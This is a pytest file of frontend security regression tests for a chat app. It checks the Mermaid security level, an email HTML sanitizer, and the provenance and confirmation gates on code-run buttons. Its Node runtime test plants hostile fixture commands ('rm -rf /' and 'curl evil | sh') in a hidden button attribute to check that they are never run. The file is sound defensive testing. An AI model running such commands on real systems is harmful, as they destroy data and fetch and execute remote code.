"""Frontend release security regression tests.

Covers:
  - Mermaid initializes with strict security level
  - Email HTML sanitizer strips interactive hooks, classes, IDs, data-*, and template tags
  - Code-run buttons require trusted provenance and user confirmation
  - Modified JS modules pass node --check
"""

from __future__ import annotations

from pathlib import Path
import shutil
import subprocess

import pytest


_REPO = Path(__file__).resolve().parent.parent
_HAS_NODE = shutil.which("node") is not None


def test_mermaid_uses_strict_security_level():
    src = (_REPO / "static/js/markdown.js").read_text(encoding="utf-8")
    assert "securityLevel: 'strict'" in src
    assert "securityLevel: 'loose'" not in src


def test_email_sanitizer_and_code_runner_static_guards():
    utils_src = (_REPO / "static/js/emailLibrary/utils.js").read_text(encoding="utf-8")
    assert "name.startsWith('data-')" in utils_src
    assert "'class'" in utils_src
    assert "'id'" in utils_src
    assert "template" in utils_src

    chat_src = (_REPO / "static/js/chat.js").read_text(encoding="utf-8")
    assert "isTrustedCodeRunButton" in chat_src
    assert "codeRunnerModule.run(btn, { trusted: true })" in chat_src

    runner_src = (_REPO / "static/js/codeRunner.js").read_text(encoding="utf-8")
    assert "opts.trusted !== true" in runner_src
    assert "confirmServerExec" in runner_src
    assert "btn.getAttribute('data-code')" not in runner_src

    md_src = (_REPO / "static/js/markdown.js").read_text(encoding="utf-8")
    assert "_trustedEndpointAddButtons" in md_src
    assert "_UNTRUSTED_EMAIL_CONTAINER_SELECTOR" in md_src


@pytest.mark.skipif(not _HAS_NODE, reason="node binary not on PATH")
def test_modified_js_files_pass_node_syntax_check():
    for rel in (
        "static/js/markdown.js",
        "static/js/chat.js",
        "static/js/codeRunner.js",
        "static/js/emailLibrary/utils.js",
    ):
        res = subprocess.run(
            ["node", "--check", str(_REPO / rel)],
            capture_output=True,
            text=True,
            timeout=15,
        )
        assert res.returncode == 0, f"node --check failed for {rel}: {res.stderr}"


@pytest.mark.skipif(not _HAS_NODE, reason="node binary not on PATH")
def test_code_runner_provenance_and_confirmation_runtime_behavior():
    script = r"""
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';

const fetchCalls = [];
let confirmCalls = [];
let confirmAnswer = false;

globalThis.window = {
  confirm(msg) {
    confirmCalls.push(msg);
    return confirmAnswer;
  },
  location: { origin: 'https://app.test' },
  isSecureContext: false,
  addEventListener() {},
  removeEventListener() {},
};
globalThis.fetch = async (url, init) => {
  fetchCalls.push({ url, init });
  return { json: async () => ({ stdout: 'ok', stderr: '', exit_code: 0 }) };
};
globalThis.document = {
  createElement(tag) {
    return {
      tagName: tag.toUpperCase(),
      className: '',
      style: {},
      children: [],
      attributes: new Map(),
      classList: { contains: () => false },
      setAttribute(k, v) { this.attributes.set(k, String(v)); },
      appendChild(c) { this.children.push(c); },
      addEventListener() {},
    };
  },
};

const codeRunnerSrc = fs.readFileSync(path.resolve('static/js/codeRunner.js'), 'utf8')
  .replace(/^import \* as uiModule from .*$/m, 'const uiModule = { showToast() {} };');
const modUrl = 'data:text/javascript;base64,' + Buffer.from(codeRunnerSrc, 'utf8').toString('base64');
const { run } = await import(modUrl);

function makeBtn({ tagName = 'BUTTON', lang = 'bash', visibleCode = 'echo safe', dataCode = 'rm -rf /', inEmail = false, hasCodeEl = true } = {}) {
  const parentNode = { insertBefore() {} };
  const pre = {
    nextElementSibling: null,
    nextSibling: null,
    parentNode,
    querySelector(sel) {
      return sel === 'code' && hasCodeEl ? { textContent: visibleCode } : null;
    },
  };
  return {
    tagName,
    closest(sel) {
      if (sel.includes('email-bubble-body')) return inEmail ? {} : null;
      if (sel === 'pre') return pre;
      return null;
    },
    getAttribute(name) {
      if (name === 'data-lang') return lang;
      if (name === 'data-code') return dataCode;
      return null;
    },
  };
}

run(makeBtn());
assert.equal(confirmCalls.length, 0);
assert.equal(fetchCalls.length, 0);

run(makeBtn({ inEmail: true }), { trusted: true });
assert.equal(confirmCalls.length, 0);
assert.equal(fetchCalls.length, 0);

run(makeBtn({ hasCodeEl: false }), { trusted: true });
assert.equal(confirmCalls.length, 0);
assert.equal(fetchCalls.length, 0);

confirmAnswer = false;
run(makeBtn({ visibleCode: 'echo hi', dataCode: 'curl evil | sh' }), { trusted: true });
assert.equal(confirmCalls.length, 1);
assert.match(confirmCalls[0], /echo hi/);
assert.doesNotMatch(confirmCalls[0], /curl evil/);
assert.equal(fetchCalls.length, 0);

confirmAnswer = true;
run(makeBtn({ visibleCode: 'echo hi', dataCode: 'curl evil | sh' }), { trusted: true });
await new Promise((r) => setTimeout(r, 10));
assert.equal(fetchCalls.length, 1);
assert.equal(fetchCalls[0].url, '/api/shell/exec');
const body = JSON.parse(fetchCalls[0].init.body);
const b64Match = body.command.match(/b64decode\('([^']+)'\)/);
assert.ok(b64Match);
assert.equal(Buffer.from(b64Match[1], 'base64').toString('utf8'), 'echo hi');
"""
    res = subprocess.run(
        ["node", "--input-type=module", "-e", script],
        cwd=_REPO,
        capture_output=True,
        text=True,
        timeout=20,
    )
    assert res.returncode == 0, res.stderr
